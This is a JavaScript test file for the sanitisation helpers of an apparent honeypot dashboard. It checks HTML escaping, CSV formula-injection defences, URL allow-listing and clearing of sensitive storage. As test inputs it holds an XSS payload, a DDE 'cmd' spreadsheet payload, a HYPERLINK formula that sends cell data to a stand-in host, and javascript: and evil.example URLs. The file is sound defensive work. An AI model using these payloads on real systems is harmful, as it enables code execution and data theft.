// Run with: cd frontend && node --test src/__tests__/*.test.js
import { test } from "node:test";
import assert from "node:assert/strict";
import {
  escapeHtml,
  toCsvCell,
  toCsv,
  safeExternalUrl,
  displayText,
  clearSensitiveStorage,
  SENSITIVE_STORAGE_KEYS,
} from "../lib/sanitize.js";

test("escapeHtml escapes all HTML-significant characters", () => {
  assert.equal(escapeHtml(`<img src=x onerror="alert('1')">&\``), "&lt;img src=x onerror=&quot;alert(&#39;1&#39;)&quot;&gt;&amp;&#96;");
});

test("escapeHtml neutralises a typical GeoIP city payload", () => {
  const out = escapeHtml("<script>fetch('/api/csrf')</script>");
  assert.ok(!out.includes("<"));
  assert.ok(!out.includes(">"));
  assert.equal(out, "&lt;script&gt;fetch(&#39;/api/csrf&#39;)&lt;/script&gt;");
});

test("escapeHtml handles null/undefined/numbers", () => {
  assert.equal(escapeHtml(null), "");
  assert.equal(escapeHtml(undefined), "");
  assert.equal(escapeHtml(0), "0");
  assert.equal(escapeHtml(42), "42");
  assert.equal(escapeHtml("203.0.113.9"), "203.0.113.9");
});

test("escapeHtml does not double-decode existing entities", () => {
  assert.equal(escapeHtml("&lt;"), "&amp;lt;");
});

test("toCsvCell quotes plain values and doubles inner quotes", () => {
  assert.equal(toCsvCell("root"), '"root"');
  assert.equal(toCsvCell('say "hi"'), '"say ""hi"""');
  assert.equal(toCsvCell("a,b\nc"), '"a,b\nc"');
});

test("toCsvCell prefixes formula-trigger characters with an apostrophe", () => {
  for (const prefix of ["=", "+", "-", "@", "\t", "\r"]) {
    const cell = toCsvCell(`${prefix}cmd|' /C calc'!A0`);
    assert.ok(cell.startsWith(`"'${prefix}`), `prefix ${JSON.stringify(prefix)} -> ${cell}`);
  }
  assert.equal(
    toCsvCell('=HYPERLINK("http://x/?"&A1)'),
    '"\'=HYPERLINK(""http://x/?""&A1)"'
  );
});

test("toCsvCell does not touch safe leading characters", () => {
  assert.equal(toCsvCell("admin=1"), '"admin=1"');
  assert.equal(toCsvCell(" =1"), '" =1"');
  assert.equal(toCsvCell("2026-12-09 10:00:00 UTC"), '"2026-12-09 10:00:00 UTC"');
});

test("toCsvCell handles null/undefined/numbers/objects", () => {
  assert.equal(toCsvCell(null), '""');
  assert.equal(toCsvCell(undefined), '""');
  assert.equal(toCsvCell(22), '"22"');
  assert.equal(toCsvCell(-5), "\"'-5\"");
  assert.equal(toCsvCell({ a: 1 }), '"{""a"":1}"');
});

test("toCsv builds a BOM-prefixed CRLF document using toCsvCell for every cell", () => {
  const csv = toCsv(["User", "Pass"], [["root", "=1+1"], ["@admin", null]]);
  assert.equal(csv, '﻿"User","Pass"\r\n"root","\'=1+1"\r\n"\'@admin",""\r\n');
});

test("safeExternalUrl allows only http(s)/ftp absolute URLs", () => {
  assert.equal(safeExternalUrl("http://example.com/x.sh"), "http://example.com/x.sh");
  assert.equal(safeExternalUrl(" HTTPS://example.com "), "HTTPS://example.com");
  assert.equal(safeExternalUrl("ftp://10.0.0.1/a"), "ftp://10.0.0.1/a");
  assert.equal(safeExternalUrl("javascript:alert(1)"), null);
  assert.equal(safeExternalUrl(" javascript:alert(1)"), null);
  assert.equal(safeExternalUrl("data:text/html,<b>"), null);
  assert.equal(safeExternalUrl("//evil.example"), null);
  assert.equal(safeExternalUrl(undefined), null);
  assert.equal(safeExternalUrl({}), null);
});

test("displayText never returns a non-string", () => {
  assert.equal(displayText(undefined, "N/A"), "N/A");
  assert.equal(displayText("", "N/A"), "N/A");
  assert.equal(displayText(0), "0");
  assert.equal(displayText({ x: 1 }), '{"x":1}');
});

test("clearSensitiveStorage removes alert keys but keeps theme preferences", () => {
  const store = new Map([
    ["honeypot_alerts", "[{\"ip\":\"203.0.113.9\"}]"],
    ["honeypot_unread_count", "3"],
    ["honeypot-director-theme", "nebula"],
  ]);
  const storage = { removeItem: (k) => store.delete(k) };
  clearSensitiveStorage(storage);
  for (const key of SENSITIVE_STORAGE_KEYS) {
    assert.equal(store.has(key), false);
  }
  assert.equal(store.get("honeypot-director-theme"), "nebula");
  // must not throw on missing / broken storage
  clearSensitiveStorage(null);
  clearSensitiveStorage({ removeItem() { throw new Error("SecurityError"); } });
});
